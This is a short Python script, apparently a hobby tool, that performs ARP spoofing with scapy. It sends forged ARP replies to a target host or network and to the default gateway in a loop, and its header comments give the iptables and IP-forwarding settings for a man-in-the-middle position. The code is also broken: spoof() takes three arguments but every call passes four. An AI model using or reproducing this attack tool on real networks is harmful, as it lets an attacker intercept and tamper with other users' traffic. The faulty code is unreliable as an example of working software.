#!/usr/bin/env python3

# Before using check this -> iptables --policy FORWARD ACCEPT
# File /proc/sys/net/ipv4/ip_forward must be set to 1

import argparse
import ipaddress
import time
import scapy.all as scapy

from termcolor import colored

def getArguments():
    parser = argparse.ArgumentParser(description='ARP Spoofer')

    parser.add_argument('-t', '--target', help='Target address or network', type=str, required=True)
    parser.add_argument('-r', '--router', help='Default gateway IP address', type=str, required=True)
    parser.add_argument('-m', '--mac', help='Attacker mac address', type=str, required=True)
    parser.add_argument('-mt', '--mactarget', help='Mac target address', type=str, required=True)
    parser.add_argument('-mr', '--macrouter', help='Mac router address', type=str, required=True)

    return parser.parse_args()

def parseTarget(str):
    try:
        ip = ipaddress.ip_address(str)
        return [ip]


    except ValueError:
        try:
            network = ipaddress.ip_network(str, strict=False)
            return list(network.hosts())

        except ValueError:
            print(colored("[*] Invalid IP adress or network", "red"))
            exit(1)

def spoof(target, spoofIp, macAddress):
    arpPacket = scapy.ARP(op=2, psrc=str(spoofIp), pdst=str(target), hwsrc=macAddress)
    scapy.send(arpPacket, verbose=False)

def main():
    args = getArguments()

    defGateway = parseTarget(args.router)[0]
    targets = parseTarget(args.target)

    try:
        while True:
            for target in targets:
                spoof(target, defGateway, args.mac, args.mactarget)
                spoof(defGateway, target ,args.mac, args.macrouter)
                time.sleep(2)

    except KeyboardInterrupt:
        print(colored("[*] Exiting spoofer", "red"))

if __name__ == "__main__":
    main()
